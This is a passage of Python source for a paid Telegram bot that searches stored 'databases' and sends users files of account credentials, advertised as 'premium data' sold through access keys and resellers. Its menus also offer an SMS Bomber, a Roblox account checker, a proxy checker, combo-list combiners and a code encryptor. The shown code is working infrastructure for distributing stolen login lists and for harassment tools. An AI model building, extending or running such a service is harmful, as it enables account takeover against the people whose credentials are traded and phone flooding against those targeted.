    if user_id not in AWAITING_SEARCH_KEYWORD:
        return

    keyword = update.message.text.strip()
    if not keyword:
        await update.message.reply_text("⚠️ Please enter a valid keyword!")
        return

    context.user_data["search_keyword"] = keyword
    AWAITING_SEARCH_KEYWORD.discard(user_id)
    AWAITING_SEARCH_LINES.add(user_id)
    
    await update.message.reply_text(
        f"🔍 Searching for: `{keyword}`\n\n"
        f"How many accounts would you like to generate? (1-{MAX_RESULTS}):",
        parse_mode="Markdown",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("❌ Cancel", callback_data="cancel_search_input")]
        ])
    )

async def handle_search_lines_input(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SEARCH_LINES:
        return

    try:
        num_lines = min(MAX_RESULTS, max(1, int(update.message.text.strip())))
    except ValueError:
        await update.message.reply_text(f"⚠️ Please enter a number between 1-{MAX_RESULTS}!")
        return

    context.user_data["search_lines"] = num_lines
    AWAITING_SEARCH_LINES.discard(user_id)

    inline_keyboard = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔗 Keep URLs", callback_data="search_keep_urls"),
            InlineKeyboardButton("🧹 Remove URLs", callback_data="search_remove_urls")
        ],
        [
            InlineKeyboardButton("❌ Cancel", callback_data="cancel_search_input")
        ]
    ])

    keyword = context.user_data.get("search_keyword", "Unknown")
    
    await update.message.reply_text(
        f"🎯 *Search Configuration* 🎯\n\n"
        f"• Keyword: `{keyword}`\n"
        f"• Lines: `{num_lines}`\n\n"
        "Choose how you want the results formatted:",
        parse_mode="Markdown",
        reply_markup=inline_keyboard
    )

async def execute_search(update: Update, context: CallbackContext, keep_urls: bool):
    query = update.callback_query
    await query.answer()
    
    user_id = update.effective_user.id
    current_message = query.message

    try:
        keyword = context.user_data.get("search_keyword", "")
        num_lines = context.user_data.get("search_lines", 100)
        
        if not keyword:
            await current_message.edit_text("❌ Search keyword not found!")
            return

        cancel_event = asyncio.Event()
        ACTIVE_SEARCHES[user_id] = cancel_event

        progress_msg = await current_message.edit_text(
            f"🔍 *Searching for '{keyword}'* 🔍\n\n"
            "⏳ Scanning databases... This may take a moment.\n\n"
            "⚡ *Turbo search activated!*",
            parse_mode="Markdown"
        )

        results = await mega_parallel_search(keyword, keep_urls, cancel_event)
        
        if user_id in ACTIVE_SEARCHES:
            del ACTIVE_SEARCHES[user_id]

        if cancel_event.is_set():
            await progress_msg.edit_text("⏹️ Search cancelled")
            return
            
        if not results:
            await progress_msg.edit_text(
                f"❌ *No results found for '{keyword}'*\n\n"
                "Try a different keyword or check your spelling.",
                parse_mode="Markdown"
            )
            return
        
        final_results = random.sample(results, min(num_lines, len(results)))

        if user_id not in USER_STATS:
            USER_STATS[user_id] = {"generations": 0, "last_active": None}
        USER_STATS[user_id]["generations"] += 1
        USER_STATS[user_id]["last_active"] = datetime.datetime.now().isoformat()
        save_access()

        keyword_lower = keyword.lower().strip()
        if keyword_lower not in KEYWORD_STATS:
            KEYWORD_STATS[keyword_lower] = {'searches': 0, 'lines': 0}
        KEYWORD_STATS[keyword_lower]['searches'] += 1
        KEYWORD_STATS[keyword_lower]['lines'] += len(final_results)
        save_keyword_stats()

        timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"CharmSearch_{keyword}_{timestamp}.txt"
        filepath = GENERATED_DIR / filename
        
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(f"🔍 SEAN RESULTS\n")
            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━\n")
            f.write(f"Keyword: {keyword}\n")
            f.write(f"Results: {len(final_results)}\n")
            f.write(f"Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Format: {'Full URLs' if keep_urls else 'Credentials Only'}\n")
            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━\n\n")
            
            for i, line in enumerate(final_results, 1):
                f.write(f"{line}\n")

        with open(filepath, 'rb') as f:
            caption = (
                                f"✅ *Search Complete!* ✅\n\n"
                f"📊 *Results for '{keyword}':*\n"
                f"• 📝 Accounts found: {len(final_results)}\n"
                f"• 🔍 Search type: {'Full URLs' if keep_urls else 'Credentials Only'}\n"
                f"• 👤 Generated for: {update.effective_user.first_name}\n"
                f"• ⏰ Generated: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}\n\n"
                f"✨ *Powered by {BOT_DISPLAY_NAME}*"
            )
            
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=f,
                filename=filename,
                caption=caption,
                parse_mode="Markdown"
            )

        asyncio.create_task(delete_generated_file(filepath))
        await progress_msg.delete()

    except Exception as e:
        logging.error(f"Search execution error: {e}")
        await current_message.edit_text(
            "❌ *Search failed!*\n\n"
            "An error occurred during the search. Please try again.",
            parse_mode="Markdown"
        )
    finally:
        if user_id in ACTIVE_SEARCHES:
            del ACTIVE_SEARCHES[user_id]

# ==================== START COMMAND ====================
async def start(update: Update, context: CallbackContext, edit_message_id: Optional[int] = None):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user = update.message.from_user if update.message else update.callback_query.from_user if update.callback_query else None
    if not user:
        return
        
    user_id = user.id
    
    if user_id not in USER_ROLES:
        USER_ROLES[user_id] = "user"
        save_access()
    
    if user_id not in USER_STATS:
        USER_STATS[user_id] = {"generations": 0, "last_active": None}
    
    if user_id not in USER_ACCESS:
        USER_ACCESS[user_id] = 0
    
    USER_STATS[user_id]["last_active"] = datetime.datetime.now().isoformat()
    save_access()
    
    if not hasattr(context.bot_data, 'available_tools'):
        context.bot_data['available_tools'] = {}
    
    inline_keyboard_layout = []

    if is_at_least_role(user_id, "owner"):
        inline_keyboard_layout = [
            [InlineKeyboardButton("🔍 Search Database", callback_data="start_search"),
             InlineKeyboardButton("📂 Generate Files", callback_data="show_generate_menu")],
            [InlineKeyboardButton("📊 My Statistics", callback_data="show_stats"),
             InlineKeyboardButton("♨️ Use Access Key", callback_data="prompt_key")],
            [InlineKeyboardButton("🔐 Python Encryptor", callback_data="start_encryption"),
             InlineKeyboardButton("📱 SMS Bomber", callback_data="start_sms_bomber")],
            [InlineKeyboardButton("🛡️ Proxy Checker", callback_data="start_proxy_checker"),
             InlineKeyboardButton("🎮 Roblox Checker", callback_data="start_roblox_checker")],
            [InlineKeyboardButton("🔍 Player Lookup", callback_data="start_lookup")],
            [InlineKeyboardButton("📤 Upload to DB", callback_data="upload_to_database")],
            [InlineKeyboardButton("🔗 Combo Combiner", callback_data="combo_combiner"),
             InlineKeyboardButton("🌐 URL Remover", callback_data="url_remover")],
            [InlineKeyboardButton("🔄 Duplicate Remover", callback_data="duplicate_remover"),
             InlineKeyboardButton("✂️ Split TXT", callback_data="split_txt")],
            [InlineKeyboardButton("🐍 Python Tools", callback_data="python_tools"),
             InlineKeyboardButton("🔑 Generate Keys", callback_data="admin_gen_key_single")],
            [InlineKeyboardButton("👑 Admin Panel", callback_data="show_admin_panel")],
            [InlineKeyboardButton("📣 Send Announcement", callback_data="admin_announce"),
             InlineKeyboardButton("🔴 Revoke Access", callback_data="admin_revoke")],
            [InlineKeyboardButton("📋 User List", callback_data="admin_users"),
             InlineKeyboardButton("💾 Database Status", callback_data="show_db_status")],
            [InlineKeyboardButton("🗑️ Delete Single Key", callback_data="admin_delete_single_key")],
            [InlineKeyboardButton("🛠️ Maintenance Mode", callback_data="show_maintenance_options")],
            [InlineKeyboardButton("✅ Auto-Approve Keys", callback_data="toggle_auto_approve"),
             InlineKeyboardButton("📋 Approve Pending", callback_data="approve_pending_keys")],
            [InlineKeyboardButton("👥 Manage Roles", callback_data="admin_manage_roles")],
            [InlineKeyboardButton("💬 Feedback", callback_data="prompt_feedback")]
        ]
    elif is_at_least_role(user_id, "reseller"):
        inline_keyboard_layout = [
            [InlineKeyboardButton("🔍 Search Database", callback_data="start_search"),
             InlineKeyboardButton("📂 Generate Files", callback_data="show_generate_menu")],
            [InlineKeyboardButton("📊 My Statistics", callback_data="show_stats"),
             InlineKeyboardButton("♨️ Use Access Key", callback_data="prompt_key")],
            [InlineKeyboardButton("🔐 Python Encryptor", callback_data="start_encryption"),
             InlineKeyboardButton("📱 SMS Bomber", callback_data="start_sms_bomber")],
            [InlineKeyboardButton("🛡️ Proxy Checker", callback_data="start_proxy_checker"),
             InlineKeyboardButton("🎮 Roblox Checker", callback_data="start_roblox_checker")],
            [InlineKeyboardButton("🔍 Player Lookup", callback_data="start_lookup")],
            [InlineKeyboardButton("📤 Upload to DB", callback_data="upload_to_database")],
            [InlineKeyboardButton("🔗 Combo Combiner", callback_data="combo_combiner"),
             InlineKeyboardButton("🌐 URL Remover", callback_data="url_remover")],
            [InlineKeyboardButton("🔄 Duplicate Remover", callback_data="duplicate_remover"),
             InlineKeyboardButton("✂️ Split TXT", callback_data="split_txt")],
            [InlineKeyboardButton("🐍 Python Tools", callback_data="python_tools"),
             InlineKeyboardButton("🔑 Generate Keys", callback_data="admin_gen_key_single")],
            [InlineKeyboardButton("📋 My Referral Stats", callback_data="reseller_stats")],
            [InlineKeyboardButton("ℹ️ Help & Info", callback_data="show_help")],
            [InlineKeyboardButton("💬 Feedback", callback_data="prompt_feedback")]
        ]
    else:
        inline_keyboard_layout = [
            [InlineKeyboardButton("🔍 Search Database", callback_data="start_search"),
             InlineKeyboardButton("📂 Generate Files", callback_data="show_generate_menu")],
            [InlineKeyboardButton("📊 My Statistics", callback_data="show_stats"),
             InlineKeyboardButton("♨️ Use Access Key", callback_data="prompt_key")],
            [InlineKeyboardButton("🔐 Python Encryptor", callback_data="start_encryption"),
             InlineKeyboardButton("📱 SMS Bomber", callback_data="start_sms_bomber")],
            [InlineKeyboardButton("🛡️ Proxy Checker", callback_data="start_proxy_checker"),
             InlineKeyboardButton("🎮 Roblox Checker", callback_data="start_roblox_checker")],
            [InlineKeyboardButton("🔍 Player Lookup", callback_data="start_lookup")],
            [InlineKeyboardButton("✂️ Split TXT", callback_data="split_txt"),
             InlineKeyboardButton("🐍 Generate Tools", callback_data="generate_tools_menu")],
            [InlineKeyboardButton("ℹ️ Help & Info", callback_data="show_help")],
            [InlineKeyboardButton("💬 Feedback", callback_data="prompt_feedback")]
        ]

    inline_reply_markup = InlineKeyboardMarkup(inline_keyboard_layout)

    try:
        temp_message_for_removal = await current_message.reply_text("Initializing bot interface...", reply_markup=ReplyKeyboardRemove())
        await temp_message_for_removal.delete()
    except Exception as e:
        logging.debug(f"Could not explicitly remove reply keyboard: {e}")
    
    access_status = "✅ Active" if has_access(user_id) else "❌ No Access"
    welcome_msg = f"👋 Welcome, {user.first_name}!\n\n🔐 *Access Status*: {access_status}\n\n✨ Use the buttons below to get started!"
    
    if edit_message_id:
        try:
            await context.bot.edit_message_text(
                chat_id=current_message.chat_id,
                message_id=edit_message_id,
                text=welcome_msg,
                reply_markup=inline_reply_markup,
                parse_mode="Markdown"
            )
        except BadRequest as e:
            await current_message.reply_text(welcome_msg, reply_markup=inline_reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(welcome_msg, reply_markup=inline_reply_markup, parse_mode="Markdown")

# ==================== GENERATE MENU ====================
async def generate_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if not has_access(user_id):
        if update.callback_query:
            await current_message.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text("🔒 Premium Access Required!\n\nContact @Tanongmoto to purchase access.", parse_mode="Markdown")
        else:
            await current_message.reply_text("🔒 Premium Access Required!\n\nContact @Tanongmoto to purchase access.", parse_mode="Markdown")
        return

    keyboard = [
        [InlineKeyboardButton("🗄️ Choose a Database", callback_data="database_menu")],
        [InlineKeyboardButton("🐍 Python Tools", callback_data="generate_tools_menu")],
        [InlineKeyboardButton("⬅️ Back to Main Menu", callback_data="back_to_main_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    menu_text = "📂 *File Generation Center* 📂\n\nSelect an option below to generate files or tools."
    
    if update.callback_query:
        await update.callback_query.message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await update.message.reply_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== DATABASE MENU ====================
async def database_menu(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message
    
    if MAINTENANCE_MODE and query.from_user.id != ADMIN_ID:
        await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    db_stats, total_lines = get_database_stats()
    
    keyboard = []
    for db_name, file_path in DATABASE_FILES.items():
        button_text = f"{db_name} ({db_stats.get(db_name, 0):,} lines)"
        keyboard.append([InlineKeyboardButton(button_text, callback_data=f"generate:{db_name}")])
    
    keyboard.append([InlineKeyboardButton("⬅️ Back to Generate Menu", callback_data="show_generate_menu")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    menu_text = f"🗄️ Database Selection 🗄️\n\n📊 *Total Available Lines*: {total_lines:,}\n📄 *Lines per Generation*: 500\n\nPlease select a database:"
    
    await current_message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== GENERATE FILE ====================
async def generate_file(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    current_message: Message = query.message
    user_id = query.from_user.id

    try:
        if MAINTENANCE_MODE and user_id != ADMIN_ID:
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
            return

        if not has_access(user_id):
            await current_message.edit_text("🔒 Access Required! You need premium access to generate files.", parse_mode="Markdown")
            return

        _, game = query.data.split(":")
        file_path = DATABASE_FILES.get(game)

        if not file_path or not os.path.exists(file_path):
            await current_message.edit_text(f"❌ Database Error!\n\nThe database for *{game}* was not found.", parse_mode="Markdown")
            return

        if os.path.getsize(file_path) == 0:
            await current_message.edit_text(f"📭 Database Empty!\n\nThe *{game}* database currently has no lines.", parse_mode="Markdown")
            return

        message = await current_message.edit_text("🔍 Scanning database...", parse_mode="Markdown")
        
        await asyncio.sleep(0.5)
        await message.edit_text("📄 Generating your custom file...", parse_mode="Markdown")
        await asyncio.sleep(0.5)
        await message.edit_text("✨ Finalizing output, almost there...", parse_mode="Markdown")

        with open(file_path, "r", encoding="utf-8", errors='ignore') as f:
            all_lines = [line.strip() for line in f if line.strip()]

        if not all_lines:
            await current_message.edit_text(f"📭 No Data Available!\n\nThe *{game}* database is currently empty.", parse_mode="Markdown")
            return

        lines_to_generate = min(500, len(all_lines))
        selected_lines = random.sample(all_lines, lines_to_generate)
        
        remaining_lines = [line for line in all_lines if line not in selected_lines]
        
        with open(file_path, "w", encoding="utf-8") as f:
            for line in remaining_lines:
                f.write(line + '\n')

        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        clean_game_name = game.replace('🌊 ', '').replace('🎮 ', '').replace('⚙️ ', '').replace('🛡️ ', '')
        result_filename = f"♨️ kai{clean_game_name}_{datetime.datetime.now().strftime('%m%d_%H%M')}.txt"
        result_filepath = GENERATED_DIR / result_filename

        with open(result_filepath, "w", encoding="utf-8") as f:
            f.write(f"♨️ {BOT_DISPLAY_NAME} Premium Database ♨️\n")
            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
            f.write(f"📂 Source: {game}\n")
            f.write(f"📄 Lines: {lines_to_generate}\n")
            f.write(f"🕒 Generated: {timestamp}\n")
            f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n")
            
            for i, line in enumerate(selected_lines, 1):
                f.write(f"{line}\n")

        with open(result_filepath, "rb") as f:
            caption = f"✅ Generated Successfully! ✅\n\n📄 {lines_to_generate:,} lines from {game}\n\n✨ *Enjoy your premium data!*"
            
            await context.bot.send_document(
                chat_id=query.message.chat_id,
                document=f,
                filename=result_filename,
                caption=caption,
                parse_mode="Markdown"
            )

        if user_id not in USER_STATS:
            USER_STATS[user_id] = {"generations": 0}
        USER_STATS[user_id]["generations"] += 1
        USER_STATS[user_id]["last_active"] = datetime.datetime.now().isoformat()
        save_access()

        asyncio.create_task(delete_generated_file(result_filepath))
        await start(update, context, edit_message_id=query.message.message_id)
        
        logging.info(f"User {user_id} generated {lines_to_generate} lines from {game}")

    except Exception as e:
        logging.error(f"Error in generate_file: {e}")
        await current_message.edit_text(f"❌ Generation Failed!\n\nAn unexpected error occurred.", parse_mode="Markdown")

# ==================== ADMIN PANEL ====================
async def admin_panel(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! This panel is for the owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! This panel is for the owner only.", parse_mode="Markdown")
        return
    
    db_stats, total_lines = get_database_stats()
    active_users = len([uid for uid in USER_ACCESS.keys() if has_access(uid)])
    total_users = len(USER_ACCESS)
    available_keys = len(ACCESS_KEYS)
    
    auto_approve_status = "✅ ON" if AUTO_APPROVE_KEYS else "❌ OFF"
    
    admin_text = (
        f"👑 ADMIN CONTROL PANEL 👑\n\n"
        f"📊 *System Overview:*\n"
        f"• Total Users: {total_users}\n"
        f"• Active Users: {active_users}\n"
        f"• Available Keys: {available_keys}\n"
        f"• Total Database Lines: {total_lines:,}\n"
        f"• Auto-Approve Keys: {auto_approve_status}\n\n"
        f"🛠️ *Maintenance Mode*: {'✅ ON' if MAINTENANCE_MODE else '❌ OFF'}\n\n"
    )
    
    keyboard = [
        [InlineKeyboardButton("🔑 Generate Single Key", callback_data="admin_gen_key_single")],
        [InlineKeyboardButton("🗝️ Generate Multiple Keys", callback_data="admin_gen_key_multi")],
        [InlineKeyboardButton("✅ Toggle Auto-Approve", callback_data="toggle_auto_approve"),
         InlineKeyboardButton("📋 Approve Pending", callback_data="approve_pending_keys")],
        [InlineKeyboardButton("📋 User List", callback_data="admin_users"),
         InlineKeyboardButton("🔴 Revoke User", callback_data="admin_revoke")],
        [InlineKeyboardButton("📣 Send Announcement", callback_data="admin_announce"),
         InlineKeyboardButton("🗑️ Delete Single Key", callback_data="admin_delete_single_key")],
        [InlineKeyboardButton("🛠️ Maintenance Mode", callback_data="show_maintenance_options")],
        [InlineKeyboardButton("👥 Manage Roles", callback_data="admin_manage_roles")],
        [InlineKeyboardButton("⬅️ Back to Main Menu", callback_data="back_to_main_menu")]
    ]
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(admin_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(admin_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== CALLBACK HANDLER ====================
async def callback_handler(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()

    current_message: Message = query.message
    if not current_message:
        return

    if query.data == "check_membership":
        await check_membership_callback(update, context)
    elif query.data == "start_search":
        await start_search(update, context)
    elif query.data == "start_lookup":
        await start_lookup_callback(update, context)
    elif query.data == "cancel_search_input":
        user_id = update.effective_user.id
        AWAITING_SEARCH_KEYWORD.discard(user_id)
        AWAITING_SEARCH_LINES.discard(user_id)
        if user_id in ACTIVE_SEARCHES:
            ACTIVE_SEARCHES[user_id].set()
        await start(update, context, edit_message_id=current_message.message_id)
    elif query.data in ["search_keep_urls", "search_remove_urls"]:
        keep_urls = query.data == "search_keep_urls"
        await execute_search(update, context, keep_urls)
    elif query.data == "start_sms_bomber":
        await start_sms_bomber(update, context)
    elif query.data == "start_proxy_checker":
        await start_proxy_checker(update, context)
    elif query.data == "start_roblox_checker":
        await start_roblox_checker(update, context)
    elif query.data == "show_generate_menu":
        await generate_menu(update, context)
    elif query.data == "database_menu":
        await database_menu(update, context)
    elif query.data.startswith("generate:"):
        await generate_file(update, context)
    elif query.data == "split_txt":
        await split_txt(update, context)
    elif query.data == "python_tools":
        await python_tools(update, context)
    elif query.data == "generate_tools_menu":
        await generate_tools_menu(update, context)
    elif query.data.startswith("gen_tool:"):
        await generate_python_tool(update, context)
    elif query.data == "prompt_key":
        await prompt_for_key(update, context)
    elif query.data == "show_stats":
        await show_stats(update, context)
    elif query.data == "show_help":
        await show_help(update, context)
    elif query.data == "show_admin_panel":
        await admin_panel(update, context)
    elif query.data == "admin_gen_key_single":
        await generate_key_command(update, context)
    elif query.data == "admin_gen_key_multi":
        await generate_key_command(update, context)
    elif query.data == "admin_users":
        await user_list(update, context)
    elif query.data == "admin_revoke":
        await revoke_access(update, context)
    elif query.data == "admin_announce":
        await send_announcement(update, context)
    elif query.data == "show_db_status":
        await database_status(update, context)
    elif query.data == "back_to_main_menu":
        await back_to_main_menu(update, context)
    elif query.data == "cancel_action":
        await cancel_action(update, context)
    elif query.data == "admin_delete_single_key":
        await prompt_delete_single_key(update, context)
    elif query.data == "show_maintenance_options":
        await show_maintenance_options(update, context)
    elif query.data == "admin_turn_on_maintenance":
        await admin_turn_on_maintenance(update, context)
    elif query.data == "admin_turn_off_maintenance":
        await admin_turn_off_maintenance(update, context)
    elif query.data == "admin_manage_roles":
        await admin_manage_roles(update, context)
    elif query.data == "admin_prompt_role_user_id":
        await admin_prompt_role_user_id(update, context)
    elif query.data.startswith("assign_role:"):
        await admin_assign_selected_role(update, context)
    elif query.data == "toggle_auto_approve":
        await toggle_auto_approve(update, context)
    elif query.data == "approve_pending_keys":
        await approve_pending_keys(update, context)
    elif query.data == "prompt_feedback":
        await prompt_feedback(update, context)
    elif query.data == "upload_to_database":
        await upload_to_database(update, context)
    elif query.data.startswith("upload_target:"):
        await handle_upload_target(update, context)
    elif query.data == "combo_combiner":
        await combo_combiner(update, context)
    elif query.data == "url_remover":
        await url_remover(update, context)
    elif query.data == "duplicate_remover":
        await duplicate_remover(update, context)
    elif query.data == "start_encryption":
        await start_encryption(update, context)
    elif query.data.startswith("enc_page_"):
        await enc_handle_pagination(update, context)
    elif query.data == "enc_current_page_noop":
        await query.answer("You are on this page.", show_alert=False)
    elif query.data == "cancel_encryption_conv":
        await cancel_encryption_conv(update, context)
    elif query.data == "reseller_stats":
        await reseller_stats(update, context)

async def start_lookup_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        await query.message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if not has_access(user_id):
        await query.message.edit_text("🔒 Premium Access Required!\n\nContact @Tanongmoto to purchase access.", parse_mode="Markdown")
        return

    AWAITING_LOOKUP_ROLE.add(user_id)
    await query.message.edit_text(
        "🔍 *Player Lookup* 🔍\n\nPlease send the **Role ID** (numbers only):\n\n💡 *Example:* `123456789`\n\nType /cancel to abort.",
        parse_mode="Markdown"
    )

# ==================== RESELLER STATS ====================
async def reseller_stats(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    user = update.effective_user
    
    keys_generated = sum(1 for key_data in ACCESS_KEYS.values() if key_data.get('created_by') == user_id)
    used_by_reseller = sum(1 for key in USED_KEYS if key in ACCESS_KEYS and ACCESS_KEYS.get(key, {}).get('created_by') == user_id)
    
    stats_text = (
        f"💼 *Reseller Statistics* 💼\n\n"
        f"👤 User: {user.first_name}\n"
        f"🆔 ID: `{user_id}`\n\n"
        f"🔑 *Key Performance:*\n"
        f"• Keys Generated: `{keys_generated}`\n"
        f"• Keys Activated: `{used_by_reseller}`\n"
        f"• Activation Rate: `{(used_by_reseller/keys_generated*100 if keys_generated > 0 else 0):.1f}%`\n\n"
        f"💎 *Premium Features:*\n"
        f"• File Generation (500 lines)\n"
        f"• Python Encryptor\n"
        f"• SMS Bomber\n"
        f"• Proxy Checker\n"
        f"• Roblox Checker\n"
        f"• Player Lookup\n"
        f"• Split TXT Tool\n"
        f"• Python Tools Generator\n\n"
        f"✨ *Keep up the great work!*"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Back to Main Menu", callback_data="back_to_main_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await update.callback_query.message.edit_text(stats_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await update.message.reply_text(stats_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== SHOW STATS ====================
async def show_stats(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    user = update.effective_user
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    user_stats = USER_STATS.get(user_id, {"generations": 0})
    access_info = USER_ACCESS.get(user_id)
    
    if user_id == ADMIN_ID:
        access_status = "👑 Administrator"
        expires_text = "♾️ Permanent"
    elif access_info is None and user_id in USER_ACCESS:
        access_status = "🌟 Lifetime Premium"
        expires_text = "♾️ Never expires"
    elif access_info and access_info > datetime.datetime.now().timestamp():
        remaining_time = access_info - datetime.datetime.now().timestamp()
        days = int(remaining_time // 86400)
        hours = int((remaining_time % 86400) // 3600)
        access_status = f"✅ Active Premium"
        expires_text = f"🗓️ {days}d {hours}h remaining"
    else:
        access_status = "❌ No Access"
        expires_text = "🚫 Expired or inactive"
    
    db_stats, total_lines = get_database_stats()
    
    stats_text = (
        f"📊 {user.first_name}'s Statistics 📊\n\n"
        f"👤 *Profile:*\n"
        f"• User ID: `{user_id}`\n"
        f"• Role: {USER_ROLES.get(user_id, 'user').capitalize()}\n\n"
        f"🔐 *Access:*\n"
        f"• Status: {access_status}\n"
        f"• Expires: {expires_text}\n\n"
        f"📈 *Usage:*\n"
        f"• Total Generations: {user_stats.get('generations', 0)}\n"
        f"• Last Active: *{user_stats.get('last_active', 'Never')[:10] if user_stats.get('last_active') else 'Never'}*\n\n"
        f"🗄️ *Database:*\n"
        f"• Total Lines: {total_lines:,}\n"
    )

    if update.callback_query:
        await update.callback_query.message.edit_text(stats_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="back_to_main_menu")]]), parse_mode="Markdown")
    else:
        await update.message.reply_text(stats_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="back_to_main_menu")]]), parse_mode="Markdown")

# ==================== SHOW HELP ====================
async def show_help(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    help_text = (
        "ℹ️ *Help & Information* ℹ️\n\n"
        "✨ *How to Use:*\n"
        "1. Join @kaichannel23 first\n"
        "2. Get an access key from @Tanongmoto\n"
        "3. Use '♨️ Use Access Key' to activate\n"
        "4. Start searching or generating files\n\n"
        "🚀 *Features:*\n"
        "• 🔍 Database Search\n"
        "• 📂 File Generation (500 lines)\n"
        "• 🔐 Python Encryptor\n"
        "• 📱 SMS Bomber\n"
        "• 🛡️ Proxy Checker (500 lines limit)\n"
        "• 🎮 Roblox Checker (500 lines limit)\n"
        "• 🔍 Player Lookup\n"
        "• ✂️ Split TXT (100-10k lines)\n"
        "• 🐍 Python Tools Generator\n\n"
        "For support: @Tanongmoto"
    )
    keyboard = [[InlineKeyboardButton("⬅️ Back", callback_data="back_to_main_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(help_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(help_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== USER LIST ====================
async def user_list(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return
    
    if not USER_ACCESS:
        message_text = "📋 No users found."
    else:
        user_text = "👥 User List 👥\n\n"
        active_count = 0
        
        for uid, access_info in USER_ACCESS.items():
            role = USER_ROLES.get(uid, "user")
            if role == "owner":
                status = "👑 Owner"
            elif role == "reseller":
                status = "💼 Reseller"
            else:
                if access_info is None:
                    status = "🌟 Lifetime"
                elif access_info and access_info > datetime.datetime.now().timestamp():
                    status = "✅ Active"
                else:
                    status = "❌ Expired"
            
            if "Active" in status or "Lifetime" in status or "Owner" in status:
                active_count += 1
            
            user_text += f"🆔 `{uid}` - {status}\n"
        
        user_text += f"\n📊 Active: {active_count}/{len(USER_ACCESS)}"
        message_text = user_text
    
    keyboard = [[InlineKeyboardButton("⬅️ Back", callback_data="show_admin_panel")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== REVOKE ACCESS ====================
